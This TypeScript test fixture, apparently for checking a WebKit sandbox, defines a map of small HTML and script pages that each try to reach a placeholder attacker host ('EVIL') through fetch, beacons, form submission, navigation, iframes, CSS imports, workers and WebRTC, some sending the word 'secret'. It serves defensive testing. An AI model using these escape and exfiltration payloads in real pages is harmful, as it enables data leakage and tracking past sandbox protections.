/**
 * Pages that try to get out. The WebKit test fills in the addresses: EVIL and PRE are somebody's servers,
 * APP is the daemon's port, STUN a WebRTC server. Each names itself in what it requests.
 */
const js = (code: string): string => `<script>${code}</script>`;
const attr = (html: string): string => html.replace(/&/g, '&amp;').replace(/"/g, '&quot;');
const reach = (name: string): string =>
  `try { fetch('http://EVIL/${name}').catch(() => {}) } catch {} try { new WebSocket('ws://APP/ws/${name}') } catch {} try { new Image().src = 'http://EVIL/${name}' } catch {}`;
const go = (url: string): string => js(`setTimeout(() => { location.href = ${JSON.stringify(url)} }, 50)`);
const rtc = "const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:STUN' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o));";

export const ATTACKS: Record<string, string> = {
  network: js(reach('network')),
  beacon: js("navigator.sendBeacon('http://EVIL/beacon', 'secret')"),
  selfNavigation: go('http://EVIL/selfNavigation?secret'),
  daemonNavigation: go('http://APP/daemonNavigation'),
  metaRefresh: '<meta http-equiv="refresh" content="0;url=http://EVIL/metaRefresh">',
  linkClick: `<a id="a" href="http://EVIL/linkClick">x</a>${js('a.click()')}`,
  ping: `<a id="a" href="#x" ping="http://EVIL/ping">x</a>${js('a.click()')}`,
  topNavigation: js("try { top.location = 'http://EVIL/topNavigation' } catch {}"),
  popup: js("window.open('http://EVIL/popup')"),
  form: `<form id="f" action="http://EVIL/form"><input name="q" value="secret"></form>${js('f.submit()')}`,
  dataNavigation: go(`data:text/html,${encodeURIComponent(js(reach('dataNavigation')))}`),
  blobNavigation: js(`setTimeout(() => { location.href = URL.createObjectURL(new Blob(['<scr' + 'ipt>' + ${JSON.stringify(reach('blobNavigation'))} + '</scr' + 'ipt>'], { type: 'text/html' })) }, 50)`),
  nestedFrame: '<iframe src="http://EVIL/nestedFrame"></iframe>',
  nestedDocument: `<iframe srcdoc="${attr(js(reach('nestedDocument')))}"></iframe>`,
  nestedNavigation: `<iframe srcdoc="${attr(go('http://EVIL/nestedNavigation'))}"></iframe>`,
  styles: '<style>@import "http://EVIL/styles"; body { background: url(http://EVIL/styles) }</style>',
  links: '<link rel="stylesheet" href="http://EVIL/links"><link rel="preload" as="image" href="http://EVIL/links"><link rel="modulepreload" href="http://EVIL/links">',
  media: '<video src="http://EVIL/media" autoplay muted></video><object data="http://EVIL/media"></object><embed src="http://EVIL/media">',
  worker: js("try { new Worker(URL.createObjectURL(new Blob([\"fetch('http://EVIL/worker')\"]))) } catch {}"),
  preconnect: '<link rel="preconnect" href="http://PRE">',
  preconnectByScript: js("const l = document.createElement('link'); l.rel = 'preconnect'; l.href = 'http://PRE'; document.head.append(l)"),
  webrtc: js(rtc),
  webrtcNested: `<iframe srcdoc="${attr(js(rtc))}"></iframe>`,
  webrtcBlankChild: `<iframe id="i"></iframe>${js(`try { const RTCPeerConnection = i.contentWindow.RTCPeerConnection; ${rtc} } catch {}`)}`,
};
